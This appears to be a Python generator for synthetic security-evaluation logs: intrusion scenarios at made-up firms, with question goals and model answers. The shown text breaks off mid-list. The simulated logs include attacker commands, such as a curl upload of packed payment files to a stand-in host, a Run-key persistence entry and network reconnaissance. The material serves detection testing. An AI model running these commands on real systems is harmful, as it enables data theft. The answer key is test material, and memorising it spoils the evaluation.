#!/usr/bin/env python3
"""Write the second set of synthetic evaluation logs: four logs, six goals each.

  python3 tools/make_eval_logs_c.py --out data/eval2

old_account (2026-10-21, 12:30-16:30, a map maker): Oskar Tamm left in September, but his account otamm
  still works on the login gateway gannet. Someone at 203.0.113.171 signs in with its password, twice.
  From the gateway they try otamm on the archive server dunlin, which does not know it, and then get in
  there as tilesync, the account of a copy job that otherwise only comes from petrel and with a key.
fake_update (2026-10-23, 08:00-12:00, a seed wholesaler): a web page gives mabalo on BRM-OFFICE3 a
  "browser update", a script. She opens it; it fetches TouchpadHelper.exe from 203.0.113.210, which adds
  itself to the programs started at sign-in, reports to 192.0.2.146 every few minutes and tries the SSH
  port of the shop server seedshop. A colleague downloads the same script but never opens it.
help_call (2026-10-27, 09:00-13:30, a pottery): a caller posing as support has the receptionist
  (fosterling, KILN-RECEP) start NearHand-Support.exe. Through it he lists the computers, opens a remote
  desktop on KILN-ACC02, packs the payment files there and uploads them to 192.0.2.201, logs in from there
  to the Linux server kilnstore, and last opens a remote desktop on KILN-DISP03.
night_shift (2026-10-29, 18:30-23:00, a weaving mill): nothing bad. The backup visits three Linux
  servers, an administrator patches and restarts them, the patch agent does the same to LOOM-APP1 and
  later to LOOM-PC14, a monitoring account logs in every 20 minutes, the on-call developer looks in from
  home, and gpellerin works late on the quarter's figures.

Each log is mostly ordinary work. Addresses are private or documentation ranges; every name is made up.
Deterministic: all randomness comes from the log's own generator.
"""
from __future__ import annotations

import argparse
import re
import sys
from dataclasses import dataclass
from datetime import datetime, timedelta
from pathlib import Path

from eval_log import EvalLog, Goal, Host, Part, Scenario, lines_where, problems, write
from make_demo_log import md5_of

S32, PF = r"C:\Windows\System32", r"C:\Program Files"
OFFICE = PF + r"\Microsoft Office\root\Office16"
EXE = {
    "explorer": r"C:\Windows\explorer.exe",
    "services": S32 + r"\services.exe",
    "svchost": S32 + r"\svchost.exe",
    "userinit": S32 + r"\userinit.exe",
    "cmd": S32 + r"\cmd.exe",
    "powershell": S32 + r"\WindowsPowerShell\v1.0\powershell.exe",
    "ssh": S32 + r"\OpenSSH\ssh.exe",
    "mstsc": S32 + r"\mstsc.exe",
    "rdpclip": S32 + r"\rdpclip.exe",
    "wscript": S32 + r"\wscript.exe",
    "reg": S32 + r"\reg.exe",
    "net": S32 + r"\net.exe",
    "notepad": S32 + r"\notepad.exe",
    "search": S32 + r"\SearchProtocolHost.exe",
    "defender": r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26090.3\MsMpEng.exe",
    "edgeupdate": r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe",
    "edge": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    "chrome": PF + r"\Google\Chrome\Application\chrome.exe",
    "firefox": PF + r"\Mozilla Firefox\firefox.exe",
    "outlook": OFFICE + r"\OUTLOOK.EXE",
    "word": OFFICE + r"\WINWORD.EXE",
    "excel": OFFICE + r"\EXCEL.EXE",
}
APP_FOR = {"docx": "word", "xlsx": "excel", "csv": "notepad", "txt": "notepad"}
CACHE = {"edge": r"Microsoft\Edge\User Data\Default\Cache\Cache_Data",
         "chrome": r"Google\Chrome\User Data\Default\Cache\Cache_Data",
         "firefox": r"Mozilla\Firefox\Profiles\k3v9x.default\cache2\entries"}
DLLS = [S32 + "\\" + d for d in (
    "winhttp.dll", "urlmon.dll", "propsys.dll", "ntmarta.dll", "msxml6.dll", "windows.storage.dll", "bcryptprimitives.dll",
    "wininet.dll", "cryptnet.dll", "uxtheme.dll", "sspicli.dll", "netapi32.dll")]
DOWNLOADS = ("delivery-note", "invoice", "price-list", "timetable", "datasheet", "order-form", "brochure", "statement")
SYSTEM, NETSVC = r"NT AUTHORITY\SYSTEM", r"NT AUTHORITY\NETWORK SERVICE"


@dataclass(frozen=True)
class Site:
    """What the PCs of one company talk to."""
    domain: str
    dns: str
    proxy: str
    mail: str
    share: Host
    cloud: str  # outside address of the office suite and the update services


@dataclass(frozen=True)
class Proc:
    host: Host
    user: str
    image: str
    key: tuple


def sec(s: float) -> timedelta:
    return timedelta(seconds=s)


def begin(log: EvalLog, t: datetime, p: Proc, args: str, parent: Proc, dlls: int = 2) -> Proc:
    """p starts, with args after its quoted path, and loads a few DLLs."""
    log.process(t, p.host, p.user, p.image, f'"{p.image}" {args}'.rstrip(), parent.image, p.key, parent.key)
    for k, d in enumerate(log.rng.sample(DLLS, dlls)):
        log.dll(t + sec(0.12 + 0.15 * k), p.host, p.user, p.image, d, p.key)
    return p


def run(log: EvalLog, t: datetime, parent: Proc, image: str, args: str = "", user: str = "", dlls: int = 2) -> Proc:
    """parent starts a new process."""
    p = Proc(parent.host, user or parent.user, image, (parent.host.name, image, len(log.items)))
    return begin(log, t, p, args, parent, dlls)


def conn(log: EvalLog, t: datetime, p: Proc, dst: str, port: int) -> int:
    """p connects to dst; returns the client port, for the server's side of the same connection."""
    log.connect(t, p.host, p.user, p.image, dst, port, p.key)
    return int(dict(log.items[-1][3])["SourcePort"])


def create(log: EvalLog, t: datetime, p: Proc, path: str) -> None:
    log.file(t, p.host, p.user, p.image, path, p.key)


def login(log: EvalLog, t: datetime, server: Host, user: str, src: str, minutes: float, how: str = "publickey",
          port: int = 0) -> None:
    """An SSH session as the server sees it, from the accepted login to the disconnect."""
    port, end = port or log.port(), t + sec(60 * minutes)
    uid = 1000 + int(md5_of(user)[:4], 16) % 900
    log.sshd(t, server, f"Accepted {how} for {user} from {src} port {port} ssh2")
    log.sshd(t, server, f"pam_unix(sshd:session): session opened for user {user}(uid={uid}) by (uid=0)")
    log.sshd(end, server, f"Received disconnect from {src} port {port}:11: disconnected by user")
    log.sshd(end, server, f"pam_unix(sshd:session): session closed for user {user}")


def ssh(log: EvalLog, t: datetime, shell: Proc, user: str, server: Host, minutes: float, how: str = "publickey",
        typo: bool = False) -> None:
    """The same from a Windows PC: ssh.exe, its connection, and the session (typo: the first password is wrong)."""
    p = run(log, t, shell, EXE["ssh"], f"{user}@{server.name}", dlls=0)
    port = conn(log, t + sec(0.4), p, server.ip, 22)
    wait = 2.5 if how == "publickey" else 6.5
    if typo:
        log.sshd(t + sec(wait), server, f"Failed password for {user} from {shell.host.ip} port {port} ssh2")
        wait += 5
    login(log, t + sec(wait), server, user, shell.host.ip, minutes, how, port)


def every(log: EvalLog, t0: datetime, t1: datetime, minutes: float, jitter: float = 4) -> list[datetime]:
    """Times of a job that runs every so many minutes."""
    n = int((t1 - t0) / sec(60 * minutes)) + 1
    return [t for k in range(n) if (t := t0 + sec(60 * minutes * k + log.rng.uniform(0, jitter))) < t1]


def desk(log: EvalLog, site: Site, host: Host, name: str, t0: datetime, t1: datetime, browser: str, folder: str, docs: tuple,
         lob: tuple[str, str, int], away: tuple = (), fresh: bool = False, gap: tuple = (60, 180)) -> dict[str, Proc]:
    """One person's work on their PC: web, mail, documents from the share, their own program (lob: image,
    server, port). Nothing happens during `away`. fresh: they sign in at t0 and start their programs."""
    rng = log.rng
    me, local = f"{site.domain}\\{name}", rf"C:\Users\{name}\AppData\Local"
    images = {"explorer": EXE["explorer"], "web": EXE[browser], "mail": EXE["outlook"], "lob": lob[0],
              "shell": EXE["powershell"]}
    ps = {n: Proc(host, me, image, (host.name, n)) for n, image in images.items()}
    t, opened = t0, []
    if fresh:
        begin(log, t, ps["explorer"], "", Proc(host, me, EXE["userinit"], (host.name, "userinit")))
        for n in ("mail", "web", "lob"):
            t += sec(rng.uniform(8, 40))
            begin(log, t, ps[n], "", ps["explorer"], 3)
    while (t := t + sec(rng.uniform(*gap))) < t1:
        if any(a <= t < b for a, b in away):
            continue
        act = rng.choices(("web", "mail", "lob", "share", "doc", "save", "cache", "download", "cloud", "dll"),
                          (8, 4, 4, 3, 2, 2, 2, 1, 1, 2))[0]
        if act == "web":
            conn(log, t, ps["web"], site.proxy, 3128)
        elif act == "mail":
            conn(log, t, ps["mail"], site.mail, 443)
        elif act == "lob":
            conn(log, t, ps["lob"], *lob[1:])
        elif act == "share":
            conn(log, t, ps["explorer"], site.share.ip, 445)
        elif act == "doc":
            doc = rng.choice(docs)
            app = APP_FOR[doc.rsplit(".", 1)[1]]
            opened.append(run(log, t, ps["explorer"], EXE[app], rf'"\\{site.share.name}\{folder}\{doc}"'))
            if app != "notepad":
                create(log, t + sec(1.1), opened[-1], rf"\\{site.share.name}\{folder}\~${doc[2:]}")
        elif act == "save" and opened:
            create(log, t, opened[-1], rf"{local}\Temp\~DF{rng.randrange(16**8):08X}.tmp")
        elif act == "cache":
            create(log, t, ps["web"], rf"{local}\{CACHE[browser]}\f_{rng.randrange(16**6):06x}")
        elif act == "download":
            create(log, t, ps["web"], rf"C:\Users\{name}\Downloads\{rng.choice(DOWNLOADS)}-{rng.randrange(1000, 9999)}.pdf")
        elif act == "cloud":
            conn(log, t, ps["mail"], site.cloud, 443)
        elif act == "dll":
            p = ps[rng.choice(("web", "mail", "lob", "explorer"))]
            log.dll(t, host, me, p.image, rng.choice(DLLS), p.key)
    return ps


def machine(log: EvalLog, site: Site, host: Host, t0: datetime, t1: datetime, boot: int = 0,
            gap: tuple = (140, 340)) -> dict[str, Proc]:
    """Windows itself: name lookups, Defender, the search indexer, update checks. boot: it has just started."""
    rng = log.rng
    ps = {n: Proc(host, user, EXE[image], (host.name, n, boot)) for n, image, user in (
        ("services", "services", SYSTEM), ("dns", "svchost", NETSVC), ("netsvcs", "svchost", SYSTEM),
        ("defender", "defender", SYSTEM))}
    t = t0
    if boot:
        for n, args in (("dns", "-k NetworkService -p"), ("netsvcs", "-k netsvcs -p"), ("defender", "")):
            begin(log, t, ps[n], args, ps["services"])
            t += sec(rng.uniform(1, 5))
    while (t := t + sec(rng.uniform(*gap))) < t1:
        act = rng.choices(("dns", "cloud", "defs", "index", "update", "dll"), (8, 2, 1, 2, 1, 2))[0]
        if act == "dns":
            conn(log, t, ps["dns"], site.dns, 53)
        elif act == "cloud":
            conn(log, t, ps["defender"], site.cloud, 443)
        elif act == "defs":
            create(log, t, ps["defender"],
                   rf"C:\ProgramData\Microsoft\Windows Defender\Scans\mpcache-{rng.randrange(16**8):08X}.bin")
        elif act == "index":
            run(log, t, ps["netsvcs"], EXE["search"], rf"Global\UsGthrFltPipeMssGthrPipe{rng.randrange(10, 99)}", dlls=1)
        elif act == "update":
            updater = run(log, t, ps["netsvcs"], EXE["edgeupdate"], "/ua /installsource scheduler", dlls=1)
            conn(log, t + sec(1.2), updater, site.cloud, 443)
        else:
            log.dll(t, host, SYSTEM, ps["netsvcs"].image, rng.choice(DLLS), ps["netsvcs"].key)
    return ps


def part(rows: list[dict], marks: list[str], *patterns: str) -> Part:
    """The lines that match every one of the regular expressions."""
    return Part(lines_where(rows, lambda line: all(re.search(p, line) for p in patterns)), marks)


def old_account(seed: int = 4101) -> Scenario:
    log = EvalLog(seed, datetime(2026, 10, 21))
    at = log.at
    site = Site("MARSHMAP", "172.22.1.2", "172.22.1.8", "172.22.1.12", Host("marsh-share", "172.22.1.20"), "192.0.2.24")
    gannet, petrel = Host("gannet", "172.22.8.10"), Host("petrel", "172.22.8.14")
    dunlin, plover = Host("dunlin", "172.22.8.21"), Host("plover", "172.22.8.30")
    people, admin = Host("MARSH-PC18", "172.22.16.18"), Host("MARSH-PC22", "172.22.16.22")
    maps = Host("MARSH-PC25", "172.22.16.25")
    t0, t1 = at(12, 30, 20), at(16, 29)
    for pc in (people, admin, maps):
        machine(log, site, pc, t0, t1)
    hr = desk(log, site, people, "nwhitlock", t0, t1, "edge", "people",
              ("Holiday planner 2026.xlsx", "Pay run October.xlsx", "Job advert surveyor.docx", "Training budget.xlsx"),
              (PF + r"\Rosterleaf\rosterleaf.exe", "172.22.1.25", 8443))
    rhee = desk(log, site, admin, "srhee", t0, t1, "firefox", "it",
                ("server list.xlsx", "change notes.txt", "licences.xlsx"),
                (PF + r"\Rackglance\rackglance.exe", plover.ip, 9090))
    carto = desk(log, site, maps, "tgoransky", t0, t1, "chrome", "maps",
                 ("Fen survey sheet 12.xlsx", "Legend wording.docx", "gauge readings.csv", "Print sizes.xlsx"),
                 (PF + r"\Tilepaint\tilepaint.exe", petrel.ip, 8080))

    # the personnel office files two leavers and a starter
    for t, doc in ((at(12, 57, 14), r"Leavers\2026-09 Tamm Oskar (otamm) exit checklist.docx"),
                   (at(13, 8, 41), r"Leavers\2026-10 Quist Hanne (hquist) exit checklist.docx"),
                   (at(15, 33, 5), r"Starters\2026-11 Varga Emil (evarga) first week.docx")):
        folder, name = doc.split("\\")
        word = run(log, t, hr["explorer"], EXE["word"], rf'"\\{site.share.name}\people\{doc}"')
        create(log, t + sec(1.2), word, rf"\\{site.share.name}\people\{folder}\~${name[2:]}")

    # ordinary SSH: the copy job, the statistics collector, two administrators' and users' sessions, a home worker
    for t in every(log, at(12, 35), t1 - sec(300), 20):
        login(log, t, dunlin, "tilesync", petrel.ip, log.rng.uniform(1, 3))
    for k, server in enumerate((gannet, petrel, dunlin)):
        for t in every(log, at(12, 40 + k), t1 - sec(60), 40):
            login(log, t, server, "statcol", plover.ip, 0.2)
    ssh(log, at(12, 33, 10), rhee["shell"], "srhee", gannet, 6)
    ssh(log, at(13, 20, 31), rhee["shell"], "srhee", petrel, 24)
    ssh(log, at(14, 27, 2), rhee["shell"], "srhee", dunlin, 21)
    ssh(log, at(15, 54, 40), rhee["shell"], "srhee", plover, 12, "password", typo=True)
    ssh(log, at(13, 2, 12), carto["shell"], "tgoransky", petrel, 9, "password")
    ssh(log, at(14, 12, 50), carto["shell"], "tgoransky", petrel, 17, "password", typo=True)
    for h, m, minutes in ((12, 44, 43), (16, 2, 21)):
        login(log, at(h, m, 8), gannet, "jlacroix", "192.0.2.77", minutes)
        login(log, at(h, m + 2, 33), petrel, "jlacroix", gannet.ip, minutes - 4)

    # the visitor
    visitor = "203.0.113.171"
    login(log, at(13, 41, 20), gannet, "otamm", visitor, 27.7, "password")
    port = log.port()
    log.sshd(at(13, 46, 5), dunlin, f"Invalid user otamm from {gannet.ip} port {port}")
    log.sshd(at(13, 46, 11), dunlin, f"Failed password for invalid user otamm from {gannet.ip} port {port} ssh2")
    log.sshd(at(13, 46, 15), dunlin, f"Connection closed by {gannet.ip} port {port} [preauth]")
    login(log, at(13, 47, 31), dunlin, "tilesync", gannet.ip, 18.1, "password")
    login(log, at(15, 12, 44), gannet, "otamm", visitor, 34.4, "password")
    login(log, at(15, 19, 26), dunlin, "tilesync", gannet.ip, 25.3, "password")

    rows = log.rows()
    parts = {
        "entry": part(rows, ["otamm"], rf"Accepted password for otamm from {visitor} "),
        "refused": part(rows, ["otamm"], r" dunlin sshd", r"(?i)invalid user otamm"),
        "hop": part(rows, [gannet.ip], rf"Accepted password for tilesync from {gannet.ip} "),
        "leaver": part(rows, ["Tamm Oskar"], r"\\Leavers\\.*Tamm Oskar"),
    }
    goals = [
        Goal("account-job", "value",
             "tilesync belongs to the copy job on petrel, and nobody is supposed to use it by hand. Has it logged in "
             "from any other machine this afternoon?",
             "Yes. Apart from the job's key logins from petrel (172.22.8.14), tilesync logged in to dunlin twice with a "
             "password from 172.22.8.10, the gateway gannet, at 13:47 and 15:19.", ["hop"], value="tilesync"),
        Goal("account-address", "value",
             "The firewall team asks about 203.0.113.171. Whose account did it use here, and when was it connected?",
             "It logged in to gannet with the password of otamm, from 13:41 to 14:09 and from 15:12 to 15:47.", ["entry"],
             value=visitor),
        Goal("account-leaver", "open", "Is anyone who no longer works for us still getting in?",
             "Yes: the account otamm of Oskar Tamm, for whom there is an exit checklist of 2026-09, logged in to gannet "
             "by password at 13:41 and 15:12 from the outside address 203.0.113.171. The other leaver, hquist, did not "
             "log in.",
             ["leaver", "entry"]),
        Goal("account-refused", "open",
             "Were all of this afternoon's refused server logins just people getting their own password wrong the first "
             "time?",
             "No. srhee (plover) and tgoransky (petrel) mistyped once and then got in, but at 13:46 dunlin refused "
             "otamm, an account it does not have, coming from the gateway 172.22.8.10.", ["refused"]),
        Goal("account-onward", "cross",
             "Follow the person who came in from outside on a former colleague's account: which server did they move on "
             "to, and under what name?",
             "otamm came in to gannet from 203.0.113.171 at 13:41; from gannet (172.22.8.10) somebody then tried otamm "
             "on dunlin and got in there as tilesync with a password at 13:47, and did so again at 15:19 during the "
             "second visit.",
             ["entry", "hop"]),
        Goal("account-copying", "none",
             "Nobody should be pulling files off the servers onto an office PC with an SCP or SFTP client. Did that happen "
             "today?",
             "Nothing shows it: the office PCs only ran ssh.exe for ordinary sessions, and no SCP or SFTP client started.",
             absent=[r"\bp?scp\b", r"sftp", r"winscp", r"filezilla", r"cyberduck", r"rsync", r"mobaxterm"],
             about=["scp", "sftp", "transfer", "copied", "copying", "pulled"]),
    ]
    return Scenario("old_account", "The account of a former employee, otamm, is used from outside on the login gateway; "
                    "from there the visitor reaches the archive server dunlin with a shared account.",
                    ("2026-10-21 12:30", "2026-10-21 16:30"), rows, parts, goals)


def fake_update(seed: int = 4204) -> Scenario:
    log = EvalLog(seed, datetime(2026, 10, 23))
    at = log.at
    site = Site("BRAMBLE", "172.24.1.2", "172.24.1.8", "172.24.1.12", Host("brm-files", "172.24.1.20"), "192.0.2.35")
    orders, buying = Host("BRM-OFFICE3", "172.24.3.41"), Host("BRM-OFFICE5", "172.24.3.45")
    admin, shop = Host("BRM-ADMIN1", "172.24.3.20"), Host("seedshop", "172.24.7.12")
    t1 = at(11, 58)
    stock = (PF + r"\Sackledger\sackledger.exe", "172.24.1.25", 8443)
    desks = {}
    for pc, name, t, browser, folder, docs, lob in (
            (orders, "mabalo", at(8, 4, 12), "chrome", "orders",
             ("Standing orders.xlsx", "Reply late delivery.docx", "Open orders week 43.xlsx", "packing list.csv"), stock),
            (buying, "kwestergaard", at(8, 17, 40), "edge", "buying",
             ("Seed potatoes offer.docx", "Supplier prices.xlsx", "Frost cover quantities.xlsx"), stock),
            (admin, "vstolarz", at(8, 1, 35), "firefox", "it",
             ("Printer list.xlsx", "holiday cover.txt", "Shop release notes.docx"),
             (PF + r"\Wirepanel\wirepanel.exe", "172.24.1.30", 9090))):
        machine(log, site, pc, at(8, 0, 30), t1)
        # the sign-in script maps the share and sets the screen lock
        me = Proc(pc, f"{site.domain}\\{name}", EXE["userinit"], (pc.name, "userinit"))
        script = run(log, t, me, EXE["wscript"], rf"//B \\{site.share.name}\netlogon\signin.vbs")
        run(log, t + sec(2.1), script, EXE["net"], rf"use S: \\{site.share.name}\shared", dlls=0)
        run(log, t + sec(3.4), script, EXE["reg"],
            r'add "HKCU\Control Panel\Desktop" /v ScreenSaveTimeOut /t REG_SZ /d 600 /f', dlls=0)
        desks[pc] = desk(log, site, pc, name, t + sec(20), t1, browser, folder, docs, lob, fresh=True)

    # ordinary SSH on the shop server: the stock feed, the administrator, an outside web designer
    for t in every(log, at(8, 3, 30), t1 - sec(240), 15):
        login(log, t, shop, "stockfeed", "172.24.1.25", log.rng.uniform(0.5, 1.5))
    ssh(log, at(8, 41, 12), desks[admin]["shell"], "vstolarz", shop, 14, "password")
    ssh(log, at(10, 33, 47), desks[admin]["shell"], "vstolarz", shop, 22, "password", typo=True)
    for h, m, minutes in ((9, 6, 37), (11, 12, 26)):
        login(log, at(h, m, 19), shop, "aduchamp", "192.0.2.61", minutes)

    # the fake update: opened on one PC, only downloaded on the other
    fetched_from, reports_to, name = "203.0.113.210", "192.0.2.146", "Browser_Update_131.0.js"
    create(log, at(9, 31, 12.4), desks[orders]["web"], rf"C:\Users\mabalo\Downloads\{name}")
    create(log, at(10, 5, 33.7), desks[buying]["web"], rf"C:\Users\kwestergaard\Downloads\{name}")
    script = run(log, at(9, 31, 50.2), desks[orders]["explorer"], EXE["wscript"],
                 rf'"C:\Users\mabalo\Downloads\{name}"', dlls=3)
    conn(log, at(9, 31, 54.1), script, fetched_from, 443)
    conn(log, at(9, 32, 11.6), script, fetched_from, 443)
    helper_path = r"C:\Users\mabalo\AppData\Local\TouchpadHelper\TouchpadHelper.exe"
    create(log, at(9, 32, 20.3), script, helper_path)
    helper = run(log, at(9, 32, 24.8), script, helper_path, dlls=3)
    run(log, at(9, 32, 41.5), helper, EXE["reg"], r"add HKCU\Software\Microsoft\Windows\CurrentVersion\Run "
        rf'/v TouchpadHelper /t REG_SZ /d "{helper_path}" /f', dlls=0)
    for t in every(log, at(9, 33, 20), t1, 7, 25):
        conn(log, t, helper, reports_to, 443)
    for t in every(log, at(10, 41, 5), at(11, 28), 9, 40):
        port = conn(log, t, helper, shop.ip, 22)
        log.sshd(t + sec(2), shop, f"Connection closed by {orders.ip} port {port} [preauth]")

    rows = log.rows()
    parts = {
        "run": part(rows, [name], r" EventID=1 ", r"wscript\.exe", re.escape(name)),
        "fetch": part(rows, [fetched_from], rf"wscript\.exe .*DestinationIp={fetched_from} "),
        "drop": part(rows, ["TouchpadHelper.exe"], r" EventID=(1|11) ", r"wscript\.exe", r"TouchpadHelper\.exe"),
        "settle": part(rows, ["TouchpadHelper"], r" EventID=1 ", r"CurrentVersion\\Run /v TouchpadHelper"),
        "beacon": part(rows, ["TouchpadHelper.exe"], rf"DestinationIp={reports_to} "),
        "knock": part(rows, [orders.ip], rf"Connection closed by {orders.ip} .*\[preauth\]"),
        "knocker": part(rows, ["TouchpadHelper.exe"], rf"TouchpadHelper\.exe .*DestinationIp={shop.ip} DestinationPort=22$"),
    }
    goals = [
        Goal("update-script", "value",
             "Mireia Abalo says a web page told her to open Browser_Update_131.0.js, and she did. What did it put on her "
             "PC, and where did it fetch that from?",
             "wscript.exe ran the script at 09:31, connected to 203.0.113.210 (port 443) and wrote TouchpadHelper.exe to "
             "her AppData\\Local\\TouchpadHelper folder, then started it.", ["fetch", "drop"], value=name),
        Goal("update-address", "value", "What on our side keeps contacting 192.0.2.146?",
             "TouchpadHelper.exe on BRM-OFFICE3, running as mabalo: every seven minutes or so from 09:33 until the end.",
             ["beacon"], value=reports_to),
        Goal("update-signin", "open", "Has any program arranged to be started again each time its user signs in?",
             "Yes: on BRM-OFFICE3 TouchpadHelper.exe used reg.exe at 09:32 to add itself to mabalo's Run key.", ["settle"]),
        Goal("update-opened", "open", "Did one of the staff run something they had only just downloaded from the web?",
             "Yes: mabalo on BRM-OFFICE3 opened Browser_Update_131.0.js with wscript.exe at 09:31, half a minute after "
             "Chrome saved it. kwestergaard downloaded the same file at 10:05 but did not open it.", ["run"]),
        Goal("update-knocking", "cross",
             "The shop server keeps getting SSH connections that are dropped before any login. Find the computer behind "
             "them and the program that makes them.",
             "They come from 172.24.3.41, which is BRM-OFFICE3; there TouchpadHelper.exe connects to port 22 of the shop "
             "server (172.24.7.12) at the same times, six times between 10:41 and 11:26.", ["knock", "knocker"]),
        Goal("update-mediapack", "none",
             "A supplier warns of MediaPackFix.exe, which is being passed round as a video update. Do we have it anywhere?",
             "No: nothing by that name was downloaded, started or loaded. (Another false update was: "
             "Browser_Update_131.0.js.)",
             value="MediaPackFix.exe", absent=[r"media.?pack", r"video", r"codec"],
             about=["mediapackfix", "mediapack", "video update"]),
    ]
    return Scenario("fake_update", "A web page gets a clerk to open a false browser update; the script fetches "
                    "TouchpadHelper.exe, which starts itself at sign-in, reports outside and tries the shop server's SSH "
                    "port.",
                    ("2026-10-23 08:00", "2026-10-23 12:00"), rows, parts, goals)


def remote_desktop(log: EvalLog, t: datetime, opener: Proc, target: Host) -> Proc:
    """opener's user signs in to target with mstsc.exe; returns the new session's explorer.exe."""
    client = run(log, t, opener, EXE["mstsc"], f"/v:{target.name}")
    conn(log, t + sec(0.9), client, target.ip, 3389)
    run(log, t + sec(9.2), Proc(target, NETSVC, EXE["svchost"], (target.name, "termsvc")), EXE["rdpclip"], user=opener.user)
    signin = Proc(target, opener.user, EXE["userinit"], (target.name, "userinit", len(log.items)))
    return run(log, t + sec(10.6), signin, EXE["explorer"])


def help_call(seed: int = 4304) -> Scenario:
    log = EvalLog(seed, datetime(2026, 10, 27))
    at = log.at
    server, store = Host("KILN-SRV1", "172.26.9.5"), Host("kilnstore", "172.26.9.14")
    site = Site("KILNWORKS", "172.26.1.2", "172.26.1.8", "172.26.1.12", server, "192.0.2.58")
    front, accounts = Host("KILN-RECEP", "172.26.4.31"), Host("KILN-ACC02", "172.26.4.52")
    dispatch, it = Host("KILN-DISP03", "172.26.4.63"), Host("KILN-IT01", "172.26.4.20")
    t0, t1 = at(9, 0, 15), at(13, 28)
    for pc in (front, accounts, dispatch, it, server):
        machine(log, site, pc, t0, t1, gap=(200, 460))
    glaze, till = PF + r"\Glazebook\glazebook.exe", PF + r"\Parcelway\parcelway.exe"
    gap = (80, 230)
    reception = desk(log, site, front, "fosterling", t0, t1, "chrome", "front desk",
                     ("Visitors October.xlsx", "Courier times.docx", "Course bookings.xlsx"), (glaze, "172.26.1.25", 8443),
                     away=((at(10, 22, 30), at(11, 56)),), gap=gap)  # the caller has her screen
    desk(log, site, accounts, "dachterberg", t0, t1, "edge", "accounts",
         ("Reminders.docx", "Cost centres.xlsx", "Bank dates.txt", "Clay purchases.xlsx"), (glaze, "172.26.1.25", 8443),
         away=((at(10, 28), at(12, 1)),), gap=gap)  # in a meeting
    desk(log, site, dispatch, "lmarchetti", t0, t1, "edge", "dispatch",
         ("Pallets.xlsx", "Loading plan Tuesday.xlsx", "driver notes.txt"), (till, "172.26.1.27", 8080),
         away=((at(11, 19), at(11, 58)),), gap=gap)  # at lunch
    nakamura = desk(log, site, it, "vnakamura", t0, t1, "firefox", "it",
                    ("Backup tapes.xlsx", "Phone list.xlsx", "todo.txt"),
                    (PF + r"\Netlantern\netlantern.exe", "172.26.1.30", 9090),
                    away=((at(9, 34), at(9, 56)), (at(12, 39), at(12, 58))), gap=gap)

    # the administrator's own remote desktop and SSH sessions, and two jobs on the Linux server
    for h, m, tool in ((9, 35, "eventvwr.msc"), (12, 40, "diskmgmt.msc")):
        session = remote_desktop(log, at(h, m, 21), nakamura["shell"], server)
        run(log, at(h, m + 2, 8), session, S32 + r"\mmc.exe", rf"{S32}\{tool}")
    for h, m, target in ((9, 18, server), (10, 58, store), (13, 4, server)):
        run(log, at(h, m, 33), nakamura["shell"], S32 + r"\ping.exe", f"-n 4 {target.name}", dlls=0)
    ssh(log, at(10, 59, 20), nakamura["shell"], "vnakamura", store, 16, "password")
    ssh(log, at(12, 14, 2), nakamura["shell"], "vnakamura", store, 9, "password", typo=True)
    post = Proc(server, r"KILNWORKS\svc_orderpost", PF + r"\Orderpost\orderpost.exe", (server.name, "orderpost"))
    for t in every(log, at(9, 7), t1 - sec(240), 25):
        login(log, t + sec(2), store, "orderpost", server.ip, 0.6, port=conn(log, t, post, store.ip, 22))
        create(log, t + sec(41), post, rf"C:\Orderpost\sent\{t:%H%M}.log")
    for t in every(log, at(9, 12), t1 - sec(240), 30):
        login(log, t, store, "packhouse", "172.26.9.22", log.rng.uniform(1, 3))

    # the caller: remote help at reception, a look round, then two more PCs and the Linux server
    relay, drop = "203.0.113.139", "192.0.2.201"
    helper_path = r"C:\Users\fosterling\Downloads\NearHand-Support.exe"
    create(log, at(10, 21, 37.2), reception["web"], helper_path)
    helper = run(log, at(10, 22, 4.6), reception["explorer"], helper_path, dlls=3)
    for t in every(log, at(10, 22, 7), at(11, 53), 5, 30):
        conn(log, t, helper, relay, 7443)
    prompt = run(log, at(10, 29, 2.3), helper, EXE["cmd"], dlls=0)
    for s, image, args in ((11, EXE["net"], "view /all"), (48, EXE["net"], 'group "Domain Computers" /domain'),
                           (83, S32 + r"\ARP.EXE", "-a")):
        run(log, at(10, 29, s), prompt, image, args, dlls=0)
    session = remote_desktop(log, at(10, 37, 15.5), prompt, accounts)
    prompt2 = run(log, at(10, 41, 30.1), session, EXE["cmd"], dlls=0)
    archive = r"C:\Users\Public\glaze_photos.zip"
    tar = run(log, at(10, 44, 12.7), prompt2, S32 + r"\tar.exe", rf"-a -c -f {archive} C:\Accounts\Payments\2026", dlls=0)
    create(log, at(10, 44, 13.2), tar, archive)
    curl = run(log, at(10, 51, 40.9), prompt2, S32 + r"\curl.exe", f"-k -T {archive} https://{drop}/in/", dlls=0)
    conn(log, at(10, 51, 41.6), curl, drop, 443)
    ssh(log, at(11, 2, 18.4), prompt2, "fosterling", store, 13.5, "password")
    session = remote_desktop(log, at(11, 24, 30.2), prompt, dispatch)
    run(log, at(11, 27, 12.8), session, EXE["notepad"], r'"C:\Dispatch\customer addresses.csv"')

    rows = log.rows()
    on = r"Computer={} .*User=KILNWORKS\\fosterling "
    desktop = r"Computer=KILN-RECEP .*(/v:{0} |DestinationIp={1} DestinationPort=3389$)|" + on.format("{0}")
    parts = {
        "relay": part(rows, [relay], rf"NearHand-Support\.exe .*DestinationIp={relay} "),
        "look": part(rows, ["net.exe", "arp.exe"], r"Computer=KILN-RECEP .* EventID=1 ", r"(?i)Image=\S+\\(net|arp)\.exe "),
        "other": part(rows, ["fosterling"], on.format(accounts.name)),
        "pack": part(rows, ["glaze_photos.zip"], r"tar\.exe", r"glaze_photos\.zip"),
        "upload": part(rows, [drop], r"curl\.exe", re.escape(drop)),
        "acc02": part(rows, [accounts.name, accounts.ip], desktop.format(accounts.name, accounts.ip)),
        "disp03": part(rows, [dispatch.name, dispatch.ip], desktop.format(dispatch.name, dispatch.ip)),
        "store": part(rows, [store.name, store.ip], r"Accepted password for fosterling from |"
                      rf"Computer=KILN-ACC02 .*ssh\.exe.*(@{store.name} |DestinationIp={store.ip} )"),
    }
    goals = [
        Goal("call-program", "value",
             "Reception took a call from 'support' and started NearHand-Support.exe for the man. What address was it "
             "connected to, and until when?",
             "203.0.113.139 (port 7443), from 10:22 until about 11:52, from KILN-RECEP.", ["relay"],
             value="NearHand-Support.exe"),
        Goal("call-desk", "value",
